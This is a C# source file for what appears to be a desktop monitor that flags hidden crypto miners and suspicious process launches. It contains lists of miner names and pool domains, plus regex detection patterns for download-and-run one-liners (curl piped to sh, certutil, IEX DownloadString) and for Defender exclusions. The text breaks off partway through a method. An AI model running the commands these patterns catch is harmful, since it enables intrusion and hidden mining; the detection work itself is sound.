using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;

namespace TelemetryRadar
{
    /// <summary>How a program's computing work is judged. Ordered from harmless to worst.</summary>
    public enum Verdict { Quiet, Yours, Known, Background, Suspicious, Danger }

    /// <summary>What shows that the person opened a program themselves.</summary>
    public enum Vis { None, Launched, Tray, Parent, Terminal, Window }

    public class ProcSample
    {
        public int Pid, Ppid;
        public string Name;
        public long Start; // any value that differs when a pid is reused
        public long Cpu;   // kernel + user time in 100 ns units
    }

    public class ProcDetails
    {
        public string Path, CommandLine, Services, ServiceDisplay;
        /// <summary>Linux: the program file was deleted, lives only in memory, or a user process pretends to be a kernel thread.</summary>
        public bool Deleted, MemoryOnly, FakeKernelThread;
    }

    public class AppFacts { public string Name, Publisher, OriginalName; }

    /// <summary>Everything the compute radar needs from the operating system.</summary>
    public interface IComputeSource : IDisposable
    {
        bool IsLinux { get; }
        int Cores { get; }
        /// <summary>False when the desktop doesn't let programs see each other's windows (native Wayland).</summary>
        bool CanSeeWindows { get; }
        bool HasGpu { get; }
        /// <summary>All running processes. With full=false only new and ended processes have to be right, CPU times may be old.</summary>
        List<ProcSample> Snapshot(DateTime now, bool full);
        ProcDetails Details(ProcSample p);
        AppFacts Describe(ProcSample p, ProcDetails d);
        HashSet<int> WindowPids();
        /// <summary>Processes in a terminal, or started from the desktop's app menu.</summary>
        Vis LaunchEvidence(ProcSample p, ProcDetails d);
        bool HasTrayIcon(string path);
        Dictionary<int, double> Gpu();
        /// <summary>Seconds since the last key press or mouse move, or -1 when unknown.</summary>
        double IdleSeconds(DateTime now);
        /// <summary>CPU time used by the whole computer in 100 ns units, or -1.</summary>
        long BusyTime();
        /// <summary>Processes that started since the last call, including ones that are already gone.</summary>
        List<ProcSample> DrainStarted();
        /// <summary>How many programs the system says it started since the last call, or -1 when it doesn't count them.</summary>
        int CountStarted();
        bool? IsSigned(string path);
        string Fingerprint(string path);
        List<string> FindAutostart(string path);
        bool Kill(ProcSample p, out string error);
    }

    public class Reason
    {
        public string Title, Text;
        public int Weight;
        public Reason(int w, string title, string text) { Weight = w; Title = title; Text = text; }
    }

    /// <summary>A program (all processes of the same file or service) and its computing load, as shown in the UI.</summary>
    public class ComputeApp
    {
        public string Key, Name, Publisher, ExePath, ExeName, Services, ServiceDisplay, CommandLine, StartedBy, Explanation, SettingId;
        public Verdict Verdict;
        public Vis Vis;
        public string VisText;
        public bool IsMiner, Trusted, Running, Sustained, CanStop, IsMicrosoft, IsSelf, Unaccounted;
        public double Cpu, Gpu, AvgCpu, AvgGpu, AwayCpuSec, HereCpuSec, AwayGpuSec;
        public List<Reason> Reasons = new List<Reason>();
        public List<ProcSample> Procs = new List<ProcSample>();
        public float[] CpuHistory = new float[0], GpuHistory = new float[0];
        public DateTime First, Last;
        public bool Flagged { get { return Verdict >= Verdict.Suspicious; } }
    }

    /// <summary>A program that started without a window and was noticed because it closed quickly or its command looks unsafe.</summary>
    public class Launch
    {
        public DateTime First, Last;
        public string Name, CommandLine, Parent, Decoded;
        public double Seconds; // -1 while still running
        public int Count = 1;
        public bool Suspicious;
        public List<string> Why = new List<string>();
        internal string Key;
    }

    public class ComputeSnapshot
    {
        public List<ComputeApp> Apps = new List<ComputeApp>();
        public List<Launch> Launches = new List<Launch>();
        public double TotalCpu, AwaySeconds, IdleNow = -1, MicrosoftAwaySec, OthersAwaySec;
        public bool HasGpu, CanSeeWindows = true, WarmingUp = true;
        public int FlaggedCount { get { return Apps.Count(a => a.Flagged) + Launches.Count(l => l.Suspicious); } }
        public ComputeApp Find(string key) { return Apps.FirstOrDefault(a => a.Key == key); }
    }

    public static class Verdicts
    {
        public static string Label(Verdict v)
        {
            switch (v)
            {
                case Verdict.Danger: return "Likely hidden miner";
                case Verdict.Suspicious: return "Worth checking";
                case Verdict.Background: return "No window";
                case Verdict.Known: return "Known background task";
                case Verdict.Yours: return "Opened by you";
                default: return "Quiet";
            }
        }

        public static System.Drawing.Color Color(Verdict v)
        {
            switch (v)
            {
                case Verdict.Danger: return Th.Bad;
                case Verdict.Suspicious: return Th.Warn;
                case Verdict.Background: return Th.Hex("#7048E8");
                case Verdict.Known: return Th.Faint;
                default: return Th.Good;
            }
        }
    }

    // ===================================================================== what miners and background work look like
    public static class ComputeKB
    {
        static HashSet<string> Set(string s) { return new HashSet<string>(s.Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries), StringComparer.OrdinalIgnoreCase); }

        static readonly Regex MinerName = new Regex(
            "^(xmrig.*|xmr-stak.*|minerd|cpuminer.*|cgminer.*|bfgminer.*|ethminer.*|ccminer.*|t-rex|nbminer.*|lolminer.*|phoenixminer.*|gminer.*|teamredminer.*|" +
            "nanominer.*|srbminer.*|wildrig.*|kawpowminer.*|cryptodredge.*|z-enemy.*|bzminer.*|rigel|onezerominer.*|nscpucnminer.*|nicehash.*|excavator|" +
            "kdevtmpfsi|kinsing)$", RegexOptions.IgnoreCase);

        static readonly Regex MinerArgs = new Regex(
            "stratum2?(\\+(tcp|ssl|tls|udp))?://|--donate-level|--randomx|--cpu-max-threads-hint|--cinit-|--nicehash\\b|" +
            "(-a|--algo)[= ]+\"?(rx/|randomx|cn/|cryptonight|kawpow|etchash|ethash|autolykos|octopus|kheavyhash|ghostrider|argon2/)|" +
            "--coin[= ]+\"?(monero|xmr|ravencoin|ergo|etc|kaspa)\\b", RegexOptions.IgnoreCase);

        static readonly string[] Pools = (
            "nanopool.org minexmr.com supportxmr.com moneroocean.stream 2miners.com hashvault.pro nicehash.com f2pool.com unmineable.com c3pool.com c3pool.org " +
            "herominers.com miningpoolhub.com xmrpool.eu xmrpool.net kryptex.network woolypooly.com hiveon.net hiveon.com antpool.com viabtc.com viabtc.io zergpool.com zpool.ca " +
            "prohashing.com flexpool.io dwarfpool.com xmrig.com monerohash.com monerop.com crypto-pool.fr minergate.com ethermine.org skypool.org rplant.xyz " +
            "k1pool.com luxor.tech braiins.com slushpool.com miningocean.org gntl.co.uk xmr.pt cedric-crispin.com").Split(' ');

        static readonly HashSet<int> StratumPorts = new HashSet<int> { 3333, 3334, 3335, 3336, 4444, 5555, 5556, 7777, 9000, 9999, 10128, 10300, 10343, 14433, 14444, 20128, 45560, 45700 };

        static readonly HashSet<string> Browsers = Set("chrome msedge firefox brave opera vivaldi chromium iexplore librewolf waterfox arc zen msedgewebview2 firefox-bin");
        static readonly HashSet<string> Terminals = Set("windowsterminal openconsole conhost cmd powershell pwsh wezterm-gui alacritty kitty mintty conemu64 conemu conemuc64 tabby hyper gnome-terminal-server gnome-terminal- konsole xterm xfce4-terminal ptyxis ptyxis-agent kgx tilix foot ghostty rxvt urxvt lxterminal mate-terminal terminator code cursor devenv rider64 idea64 pycharm64");
        static readonly HashSet<string> ScriptHosts = Set("cmd powershell pwsh wscript cscript mshta rundll32 regsvr32 certutil bitsadmin schtasks wmic installutil regasm msbuild");
        static readonly HashSet<string> LinuxShells = Set("sh bash dash zsh curl wget python3 python perl base64");
        static readonly HashSet<string> Interpreters = Set("cmd powershell pwsh wscript cscript mshta rundll32 python pythonw python3 node java javaw");
        static readonly HashSet<string> Monitors = Set("taskmgr procexp procexp64 processhacker systeminformer perfmon resmon htop top btop gnome-system-monitor gnome-system-mo plasma-systemmonitor plasma-systemmo ksysguard");
        // Windows programs that belong only in the Windows folder, and that malware likes to borrow the name of.
        static readonly HashSet<string> WindowsOnly = Set("svchost lsass csrss winlogon services smss wininit explorer spoolsv taskhostw taskhost dwm conhost dllhost sihost runtimebroker searchindexer ctfmon fontdrvhost audiodg wuauclt lsm wudfhost trustedinstaller");
        // Small Windows tools that never need much computing power, so miners hide inside them.
        static readonly HashSet<string> SmallTools = Set("notepad conhost cmd attrib nslookup regasm regsvcs installutil vbc csc addinprocess addinprocess32 aspnet_compiler jsc msbuild rundll32 regsvr32 dllhost ctfmon sihost calc systeminfo charmap write fontdrvhost ping tracert dialer cmstp winver");
        static readonly HashSet<string> Essential = Set("system registry memcompression csrss wininit winlogon services lsass smss svchost dwm fontdrvhost systemd init dbus-daemon systemd-logind gdm sddm lightdm xorg xwayland gnome-shell kwin_wayland kwin_x11 plasmashell explorer");
        static readonly HashSet<string> Shell = Set("explorer services svchost userinit winlogon wininit system systemd init gnome-shell plasmashell kwin_wayland xfce4-session cinnamon mate-session");

        public static string Base(string name)
        {
            if (name == null) return "";
            return name.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) ? name.Substring(0, name.Length - 4) : name;
        }

        public static bool IsBrowser(string n) { return Browsers.Contains(Base(n)); }
        public static bool IsTerminal(string n) { return Terminals.Contains(Base(n)); }
        public static bool IsMonitor(string n) { return Monitors.Contains(Base(n)); }
        public static bool IsScriptHost(string n, bool linux) { return (linux ? LinuxShells : ScriptHosts).Contains(Base(n)); }
        public static bool IsInterpreter(string n) { return Interpreters.Contains(Base(n)); }
        public static bool IsSmallTool(string n) { return SmallTools.Contains(Base(n)); }
        public static bool IsEssential(string n) { return Essential.Contains(Base(n)); }
        public static bool IsShell(string n) { return Shell.Contains(Base(n)); }
        public static bool IsMinerName(string n) { return !string.IsNullOrEmpty(n) && MinerName.IsMatch(Base(n)); }
        public static bool HasMinerArgs(string cmd) { return !string.IsNullOrEmpty(cmd) && MinerArgs.IsMatch(cmd); }
        public static bool IsStratumPort(int p) { return StratumPorts.Contains(p); }

        public static bool IsPool(string host)
        {
            if (string.IsNullOrEmpty(host)) return false;
            return Pools.Any(p => host.Equals(p, StringComparison.OrdinalIgnoreCase) || host.EndsWith("." + p, StringComparison.OrdinalIgnoreCase));
        }

        public static bool InWindowsFolder(string path)
        {
            return path != null && Regex.IsMatch(path, "^([a-z]:|\\\\systemroot)\\\\windows\\\\(?!temp\\\\)|^\\\\systemroot\\\\", RegexOptions.IgnoreCase);
        }

        /// <summary>A Windows system program name running from somewhere that isn't the Windows folder.</summary>
        public static bool IsImpostor(string name, string path)
        {
            return path != null && path.IndexOf('\\') >= 0 && WindowsOnly.Contains(Base(name)) && !InWindowsFolder(path);
        }

        public static bool IsOddFolder(string path)
        {
            if (path == null) return false;
            if (path.StartsWith("/")) return Regex.IsMatch(path, "^/(var/)?tmp/(?!\\.mount_)|^/dev/shm/|^/run/user/");
            return Regex.IsMatch(path, "\\\\AppData\\\\(Local\\\\Temp|LocalLow|Roaming)\\\\|\\\\Windows\\\\(Temp|Fonts|Help)\\\\|\\\\Users\\\\Public\\\\|\\\\\\$Recycle\\.Bin\\\\|^[a-z]:\\\\ProgramData\\\\(?!Microsoft\\\\|Package Cache\\\\)", RegexOptions.IgnoreCase);
        }

        // ------------------------------------------------------------------ commands
        static readonly Tuple<Regex, bool, string>[] BadCommands = {
            C(true, "(Add|Set)-MpPreference.{0,80}(-Exclusion|-Disable)", "Tells Windows Defender to ignore a file or folder, or turns part of it off"),
            C(true, "stratum2?(\\+\\w+)?://|--donate-level|--cinit-", "Contains crypto mining settings"),
            C(true, "certutil(\\.exe)?\\b.{0,60}-urlcache|bitsadmin(\\.exe)?\\b.{0,60}/transfer|mshta(\\.exe)?\"?\\s+\"?https?:|regsvr32.{0,60}/i:https?:", "Uses a built-in Windows tool to download and run something"),
            C(true, "\\b(DownloadString|DownloadFile|DownloadData|Invoke-WebRequest|iwr|Start-BitsTransfer)\\b.{0,300}\\b(IEX|Invoke-Expression|Start-Process)\\b|\\b(IEX|Invoke-Expression)\\b.{0,120}\\b(DownloadString|Invoke-WebRequest|iwr|irm|Invoke-RestMethod)\\b", "Downloads code from the internet and runs it straight away"),
            C(false, "\\s-e(nc|ncodedcommand|c)?\\s+[A-Za-z0-9+/=]{40,}|FromBase64String", "The command is scrambled so it can't be read at a glance"),
            C(false, "\\s-w(indowstyle)?\\s+(hidden|h|1)\\b", "Asks to run with its window hidden"),
            C(false, "(curl|wget)\\b[^|;&]*\\|\\s*(sudo\\s+)?(ba|da|z)?sh\\b|base64\\s+(-d|--decode)[^|]*\\|\\s*(ba|da|z)?sh\\b", "Downloads or unscrambles a script and runs it straight away"),
            C(false, "\\\\AppData\\\\(Local\\\\Temp|Roaming)\\\\[^\"]*\\.(vbs|js|bat|ps1|hta)\\b|\\\\Users\\\\Public\\\\[^\"]*\\.(vbs|js|bat|ps1|exe)\\b", "Runs a script from a folder that programs normally don't use"),
        };

        static Tuple<Regex, bool, string> C(bool strong, string re, string why) { return Tuple.Create(new Regex(re, RegexOptions.IgnoreCase | RegexOptions.Singleline), strong, why); }

        /// <summary>Lists what is unsafe about a command. strong is true when it's unsafe no matter who started it.</summary>
        public static List<string> CheckCommand(string cmd, out bool strong, out string decoded)
        {
            strong = false;
            decoded = null;
            var why = new List<string>();
            if (string.IsNullOrEmpty(cmd)) return why;
            decoded = DecodeCommand(cmd);
            foreach (var b in BadCommands)
                if (b.Item1.IsMatch(cmd) || (decoded != null && b.Item1.IsMatch(decoded)))
                {
                    why.Add(b.Item3);
                    if (b.Item2) strong = true;
                }
            return why;
        }

        /// <summary>Returns the readable text of a PowerShell -EncodedCommand, or null.</summary>
        public static string DecodeCommand(string cmd)
        {
            var m = Regex.Match(cmd ?? "", "\\s-e(?:nc|ncodedcommand|c)?\\s+\"?([A-Za-z0-9+/=]{16,})", RegexOptions.IgnoreCase);
            if (!m.Success) return null;
            try
            {
                var s = Encoding.Unicode.GetString(Convert.FromBase64String(m.Groups[1].Value)).Trim('\0', ' ', '\r', '\n');
                return s.Length > 0 && s.Count(c => c >= 32 && c < 127) > s.Length * 0.7 ? s : null;
            }
            catch { return null; }
        }

        // ------------------------------------------------------------------ explained background work
        class Known { public string Exe, Service, About, Setting; public bool Shares; }
        static readonly List<Known> KnownWork = BuildKnown();

        static List<Known> BuildKnown()
        {
            var l = new List<Known>();
            Action<string, string, string> e = (exes, about, setting) => { foreach (var x in exes.Split(' ')) l.Add(new Known { Exe = x, About = about, Setting = setting }); };
            Action<string, string, string> s = (svcs, about, setting) => { foreach (var x in svcs.Split(' ')) l.Add(new Known { Service = x, About = about, Setting = setting }); };
            Action<string, string> shares = (exes, about) => { foreach (var x in exes.Split(' ')) l.Add(new Known { Exe = x, About = about, Shares = true }); };
            // Windows
            e("msmpeng mpdefendercoreservice", "Microsoft Defender scanning files for malware. It often waits for the PC to be idle before a full scan.", null);
            e("searchindexer searchprotocolhost searchfilterhost", "Windows Search building its index of your files, so searches are fast. It speeds up when you step away.", null);
            e("tiworker trustedinstaller mousocoreworker wuauclt usoclient", "Windows Update installing or cleaning up updates.", null);
            e("compattelrunner devicecensus", "Microsoft Compatibility Telemetry: it scans installed programs and hardware and reports the result to Microsoft. It does nothing for you, so it's safe to turn off.", "tasks");
            e("mscorsvw ngen ngentask", ".NET preparing installed apps to start faster. It runs after updates, while the PC is idle, then stops.", null);
            e("defrag dfrgui", "Windows optimising your drives. It runs weekly while the PC is idle.", null);
            e("mrt", "Microsoft's Malicious Software Removal Tool, which runs about once a month after updates.", null);
            e("workloadssessionhost aixhost", "Windows on-device AI features (Recall, Click to Do, image and text tools). The AI model runs on your PC for your own features.", null);
            e("werfault wermgr", "Windows Error Reporting collecting details of a crash.", "wer");
            e("wmiprvse", "Windows Management service answering questions from other programs, including Telemetry Radar.", null);
            e("audiodg dwm fontdrvhost csrss", "A core part of Windows that handles sound or draws the screen.", null);
            e("system registry memcompression", "The Windows kernel, drivers and memory compression.", null);
            e("nvcontainer nvdisplay.container", "NVIDIA driver services.", null);
            s("diagtrack", "The Windows telemetry service. It collects usage data and sends it to Microsoft.", "diagtrack");
            s("dosvc", "Delivery Optimization. It downloads updates, and by default can also upload them from your PC to other PCs. This is one way Microsoft really does use your computer for others.", "delivery-opt");
            s("whesvc", "Windows Health and Optimized Experiences. It watches performance, power use and heat. Microsoft says the data stays on the PC unless you send feedback.", null);
            s("wuauserv usosvc waasmedicsvc bits", "Windows Update looking for or downloading updates.", null);
            s("sysmain", "SysMain (Superfetch) loading the programs you use often into memory.", null);
            s("schedule", "Task Scheduler running planned maintenance.", null);
            s("wsaifabricsvc", "Windows AI Fabric, which runs AI models on your PC for Windows features.", null);
            // Linux
            e("tracker-miner-fs-3 tracker-extract-3 localsearch-3 localsearch-extractor-3 baloo_file baloo_file_extractor", "Your desktop's file indexer. The word \"miner\" here means it collects file details for search, not cryptocurrency.", null);
            e("packagekitd unattended-upgr apt dpkg dnf rpm pacman snapd fwupd flatpak", "The system installing or checking for software updates.", null);
            e("updatedb updatedb.plocate mandb", "A daily task that rebuilds a search index.", null);
            e("clamd freshclam clamscan", "ClamAV scanning files for malware.", null);
            e("kswapd0", "The Linux kernel moving memory to disk because memory is nearly full.", null);
            // programs that lend the computer to others
            shares("boinc boincmgr boinc_client", "BOINC runs science projects for other people on your computer.");
            shares("fahclient fah-client fahcore_22 fahcore_23 fahcore_24 fahcore_a8 fahcore_a9", "Folding@home runs medical research work on your computer.");
            shares("ncrypt", "Norton Crypto, a miner that shipped with Norton 360.");
            shares("salad salad.bowl.service", "Salad rents your computer's power to other people in exchange for rewards.");
            shares("honeygain pawns-cli iproyalpawns earnapp peer2profit packetstream traffmonetizer repocket", "This program rents out your internet connection to other people in exchange for rewards.");
            shares("yagna golem", "Golem rents your computer's power to other people.");
            return l;
        }

        /// <summary>Explains well-known background work. Windows components only count when they really run from a Windows or Program folder.</summary>
        public static string Explain(string exe, string path, string services, out string setting, out bool shares)
        {
            setting = null;
            shares = false;
            string b = Base(exe);
            if (!string.IsNullOrEmpty(services))
            {
                foreach (var s in services.ToLowerInvariant().Split(','))
                {
                    var name = s.EndsWith(".service") ? s.Substring(0, s.Length - 8) : s;
                    var k = KnownWork.FirstOrDefault(x => x.Service == name);
                    if (k != null) { setting = k.Setting; return k.About; }
                }
            }
            var e = KnownWork.FirstOrDefault(x => x.Exe != null && x.Exe.Equals(b, StringComparison.OrdinalIgnoreCase));
            if (e == null) return null;
            if (!e.Shares && path != null)
            {
                bool ok = path.StartsWith("/") ? Regex.IsMatch(path, "^/(usr|bin|sbin|lib|lib64|snap|opt)/")
                    : InWindowsFolder(path) || Regex.IsMatch(path, "^[a-z]:\\\\(Program Files( \\(x86\\))?|ProgramData\\\\Microsoft)\\\\", RegexOptions.IgnoreCase);
                if (!ok) return null;
            }
            setting = e.Setting;
            shares = e.Shares;
            return e.About;
        }
    }

    // ===================================================================== the engine
    /// <summary>
    /// Watches every process and works out who uses the computer's power, whether the person opened that program,
    /// and whether it behaves like a hidden miner. Runs on one background thread; the UI only sees finished snapshots.
    /// </summary>
    public class ComputeEngine
    {
        class P
        {
            public ProcSample S;
            public ProcDetails D;
            public long LastCpu, Acc;
            public DateTime Seen;
            public bool Preexisting, LaunchNoted;
            public A App;
        }

        class Pt { public DateTime T; public double Cpu, Gpu; }

        class A
        {
            public string Key, Name, Publisher, OriginalName, Path, Exe;
            public ProcDetails D;
            public ProcSample Sample;
            public string Cmd;
            public readonly List<P> Procs = new List<P>();
            public readonly List<Pt> Hist = new List<Pt>();
            public readonly HashSet<string> Pools = new HashSet<string>();
            public readonly HashSet<int> OddPorts = new HashSet<int>();
            public DateTime First, Last;
            public double AwayCpu, HereCpu, AwaySec, HereSec, AwayGpu, PreMonitor = -1;
            public bool Described, Dodged, WrongParent, SignChecked, Trusted, TrustChecked;
            public bool? Signed;
            public string StartedBy;
        }

        public const double AwayAfter = 180;
        const int WindowSec = 60, HistorySec = 180;

        readonly IComputeSource src;
        readonly Dictionary<int, P> procs = new Dictionary<int, P>();
        readonly Dictionary<string, A> apps = new Dictionary<string, A>();
        readonly List<Launch> launches = new List<Launch>();
        readonly List<DateTime> births = new List<DateTime>();
        readonly List<Pt> unowned = new List<Pt>();
        readonly Dictionary<string, string> trusted;
        readonly int selfPid;
        Dictionary<int, List<ConnInfo>> conns = new Dictionary<int, List<ConnInfo>>();
        readonly object connLock = new object();
        DateTime lastFull = DateTime.MinValue, started = DateTime.MinValue, monitorAt = DateTime.MinValue;
        long lastBusy = -1;
        double awaySec;
        bool firstScan = true, monitorWasOpen;
        HashSet<int> servicesPids = new HashSet<int>();

        public ComputeEngine(IComputeSource source, int selfPid = -1, Dictionary<string, string> trusted = null)
        {
            src = source;
            this.selfPid = selfPid;
            this.trusted = trusted ?? new Dictionary<string, string>();
        }

        public void SetConnections(IEnumerable<ConnInfo> list)
        {
            var d = new Dictionary<int, List<ConnInfo>>();
            foreach (var c in list)
            {
                List<ConnInfo> l;
                if (!d.TryGetValue(c.Pid, out l)) d[c.Pid] = l = new List<ConnInfo>();
                l.Add(c);
            }
            lock (connLock) conns = d;
        }

        volatile bool recheck;

        public void SetTrusted(string key, string fingerprint)
        {
            lock (trusted) { if (fingerprint == null) trusted.Remove(key); else trusted[key] = fingerprint; recheck = true; }
        }

        // ------------------------------------------------------------------ process tracking
        /// <summary>Cheap pass, run several times a second, so that programs that close quickly are still noticed.</summary>
        public void Watch(DateTime now) { Scan(now, false); }

        void Scan(DateTime now, bool full)
        {
            if (started == DateTime.MinValue) started = now;
            var snap = src.Snapshot(now, full);
            var alive = new Dictionary<int, ProcSample>();
            foreach (var s in snap) alive[s.Pid] = s;
            // Containers bring their own service manager, so there can be more than one.
            if (!src.IsLinux) servicesPids = new HashSet<int>(snap.Where(s => ComputeKB.Base(s.Name).Equals("services", StringComparison.OrdinalIgnoreCase)).Select(s => s.Pid));

            foreach (var kv in procs.ToList())
            {
                ProcSample s;
                if (alive.TryGetValue(kv.Key, out s) && s.Start == kv.Value.S.Start) continue;
                Ended(kv.Value, now);
                procs.Remove(kv.Key);
            }
            var fresh = new List<P>();
            foreach (var s in snap)
            {
                P p;
                if (procs.TryGetValue(s.Pid, out p))
                {
                    long d = s.Cpu - p.LastCpu;
                    if (d > 0) p.Acc += d;
                    p.LastCpu = s.Cpu;
                    p.S.Cpu = s.Cpu;
                    p.S.Name = s.Name;
                    continue;
                }
                p = new P { S = s, D = src.Details(s) ?? new ProcDetails(), LastCpu = s.Cpu, Seen = now, Preexisting = firstScan };
                if (!firstScan) { p.Acc = s.Cpu; births.Add(now); }
                procs[s.Pid] = p;
                fresh.Add(p);
            }
            foreach (var p in fresh) Attach(p, now);
            foreach (var p in fresh) if (!p.Preexisting) NoteStart(p, now);

            // Programs that came and went between two looks.
            foreach (var s in src.DrainStarted())
            {
                if (firstScan) continue;
                P cur;
                if (procs.TryGetValue(s.Pid, out cur) && string.Equals(cur.S.Name, s.Name, StringComparison.OrdinalIgnoreCase)) continue;
                if (alive.ContainsKey(s.Pid)) continue;
                births.Add(now);
                if (IsOurs(s.Ppid)) continue;
                var g = new P { S = s, D = src.Details(s) ?? new ProcDetails(), Seen = now };
                ConsiderLaunch(g, now, 0);
            }
            births.RemoveAll(b => (now - b).TotalSeconds > WindowSec);
            firstScan = false;
        }

        void Attach(P p, DateTime now)
        {
            string key = KeyOf(p.S, p.D);
            A a;
            if (!apps.TryGetValue(key, out a))
            {
                a = new A { Key = key, D = p.D, Sample = p.S, Path = p.D.Path, Exe = p.S.Name, Cmd = p.D.CommandLine, First = now, StartedBy = StarterText(p) };
                apps[key] = a;
            }
            if (a.Procs.Count == 0) { a.Sample = p.S; a.D = p.D; a.Cmd = p.D.CommandLine; a.StartedBy = StarterText(p); a.TrustChecked = false; }
            // The process that carries the mining settings is the interesting one to show.
            if (ComputeKB.HasMinerArgs(p.D.CommandLine) && !ComputeKB.HasMinerArgs(a.Cmd)) a.Cmd = p.D.CommandLine;
            if (!src.IsLinux && servicesPids.Count > 0 && ComputeKB.Base(p.S.Name).Equals("svchost", StringComparison.OrdinalIgnoreCase) && !servicesPids.Contains(p.S.Ppid)) a.WrongParent = true;
            a.Procs.Add(p);
            a.Last = now;
            p.App = a;
        }

        public static string KeyOf(ProcSample s, ProcDetails d)
        {
            if (!string.IsNullOrEmpty(d.Services)) return "svc:" + d.Services.ToLowerInvariant();
            string b = !string.IsNullOrEmpty(d.Path) ? d.Path.ToLowerInvariant() : (s.Name ?? "pid " + s.Pid).ToLowerInvariant();
            // Script hosts run many unrelated things, so each command counts as its own program.
            if (ComputeKB.IsInterpreter(s.Name) && !string.IsNullOrEmpty(d.CommandLine)) b += "|" + (d.CommandLine.Length > 300 ? d.CommandLine.Substring(0, 300) : d.CommandLine);
            // A copy of svchost that hosts no service must not blend in with the real ones.
            else if (ComputeKB.Base(s.Name).Equals("svchost", StringComparison.OrdinalIgnoreCase)) b += "|" + s.Pid;
            return b.Replace('\r', ' ').Replace('\n', ' ').Replace('\t', ' ');
        }

        bool IsOurs(int pid)
        {
            for (int i = 0; i < 8 && pid > 0; i++)
            {
                if (pid == selfPid) return true;
                P p;
                if (!procs.TryGetValue(pid, out p)) return false;
                pid = p.S.Ppid;
            }
            return false;
        }

        P Parent(P p)
        {
            P q;
            if (p.S.Ppid <= 0 || p.S.Ppid == p.S.Pid || !procs.TryGetValue(p.S.Ppid, out q)) return null;
            return q.S.Start <= p.S.Start || p.S.Start == 0 ? q : null; // a younger "parent" is a reused process number
        }

        string StarterText(P p)
        {
            var q = Parent(p);
            if (q == null) return "a program that has already closed";
            string n = ComputeKB.Base(q.S.Name).ToLowerInvariant();
            string svc = (q.D.Services ?? "").ToLowerInvariant();
            if (n == "svchost") return svc.Split(',').Contains("schedule") ? "Task Scheduler (a scheduled task)" : "a Windows service" + (svc.Length > 0 ? " (" + (q.D.ServiceDisplay ?? svc) + ")" : "");
            if (n == "services") return "Windows, as a service";
            if (n == "wmiprvse") return "Windows Management (WMI), which malware can use to start itself";
            if (n == "explorer") return "Windows Explorer (you, or a startup item)";
            if (n == "cron" || n == "crond") return "cron (a scheduled task)";
            if (n == "systemd") return "systemd (a service or your session)";
            return q.S.Name;
        }

        // ------------------------------------------------------------------ programs that flash by
        void NoteStart(P p, DateTime now)
        {
            if (ComputeKB.IsMonitor(p.S.Name) && !monitorWasOpen) OnMonitorOpened(now);
            bool strong; string dec;
            if (IsOurs(p.S.Pid)) return;
            if (ComputeKB.CheckCommand(p.D.CommandLine, out strong, out dec).Count > 0) ConsiderLaunch(p, now, -1);
        }

        void Ended(P p, DateTime now)
        {
            if (p.App != null)
            {
                p.App.Procs.Remove(p);
                gone.Add(p);
            }
            if (p.Preexisting || IsOurs(p.S.Ppid) || p.S.Pid == selfPid) return;
            ConsiderLaunch(p, now, Math.Max(0.1, (now - p.Seen).TotalSeconds));
        }
        readonly List<P> gone = new List<P>();

        void ConsiderLaunch(P p, DateTime now, double seconds)
        {
            bool strong; string decoded;
            var why = ComputeKB.CheckCommand(p.D.CommandLine, out strong, out decoded);
            bool scriptHost = ComputeKB.IsScriptHost(p.S.Name, src.IsLinux);
            var par = Parent(p);
            bool fromWindow = HasVisibleAncestor(p);
            if (why.Count == 0)
            {
                if (!scriptHost || seconds < 0 || seconds > 6 || fromWindow) return;
                // Shell scripts are everyday life on Linux; only scheduled ones are worth listing.
                if (src.IsLinux && !(par != null && (par.S.Name == "cron" || par.S.Name == "crond" || par.S.Name == "atd"))) return;
            }
            string key = p.S.Name + "|" + (p.D.CommandLine ?? "") + "|" + p.S.Ppid;
            if (p.LaunchNoted)
            {
                var own = launches.FirstOrDefault(l => l.Key == key);
                if (own != null && seconds >= 0) own.Seconds = seconds;
                return;
            }
            p.LaunchNoted = true;
            var same = launches.FirstOrDefault(l => l.Name == p.S.Name && l.CommandLine == p.D.CommandLine);
            if (same != null) { same.Count++; same.Last = now; same.Seconds = seconds; same.Key = key; return; }
            launches.Insert(0, new Launch
            {
                First = now, Last = now, Name = p.S.Name, CommandLine = p.D.CommandLine, Decoded = decoded, Parent = StarterText(p), Seconds = seconds, Key = key,
                Why = why, Suspicious = strong || (why.Count > 0 && !fromWindow)
            });
            if (launches.Count > 150)
            {
                int i = launches.FindLastIndex(l => !l.Suspicious);
                launches.RemoveAt(i >= 0 ? i : launches.Count - 1);
            }
        }

        HashSet<int> windows = new HashSet<int>();

        bool HasVisibleAncestor(P p)
        {
            var q = p;
            for (int i = 0; i < 8; i++)
            {
                q = Parent(q);
                if (q == null || ComputeKB.IsShell(q.S.Name)) return false;
                if (windows.Contains(q.S.Pid) || src.LaunchEvidence(q.S, q.D) == Vis.Terminal) return true;
            }
            return false;
        }

        // ------------------------------------------------------------------ miners that pause when someone looks
        void OnMonitorOpened(DateTime now)
        {
            monitorWasOpen = true;
            monitorAt = now;
            foreach (var a in apps.Values)
            {
                var before = a.Hist.Where(h => (now - h.T).TotalSeconds <= 30).ToList();
                a.PreMonitor = before.Count >= 8 ? before.Average(h => Math.Max(h.Cpu, h.Gpu)) : -1;
            }
        }

        void CheckDodging(DateTime now)
        {
            monitorWasOpen = procs.Values.Any(p => ComputeKB.IsMonitor(p.S.Name));
            if (monitorAt == DateTime.MinValue) return;
            double since = (now - monitorAt).TotalSeconds;
            if (since < 14) return;
            foreach (var a in apps.Values)
            {
                if (a.PreMonitor >= HeavyCpu)
                {
                    var after = a.Hist.Where(h => (h.T - monitorAt).TotalSeconds >= 5).ToList();
                    if (after.Count == 0 || after.Average(h => Math.Max(h.Cpu, h.Gpu)) < a.PreMonitor * 0.1) a.Dodged = true;
                }
                a.PreMonitor = -1;
            }
            monitorAt = DateTime.MinValue;
        }

        /// <summary>The CPU share (of the whole computer) that counts as real work: 5%, or 60% of one core on big processors.</summary>
        double HeavyCpu { get { return Math.Min(5.0, 60.0 / Math.Max(1, src.Cores)); } }

        // ------------------------------------------------------------------ full pass
        public ComputeSnapshot Tick(DateTime now)
        {
            windows = src.WindowPids() ?? new HashSet<int>();
            Scan(now, true);
            double dt = lastFull == DateTime.MinValue ? 0 : (now - lastFull).TotalSeconds;
            bool usable = dt > 0.3 && dt < 30; // longer gaps mean the computer slept
            lastFull = now;
            double idle = src.IdleSeconds(now);
            int forks = src.CountStarted();
            for (int i = 0; i < Math.Min(forks, 200); i++) births.Add(now);
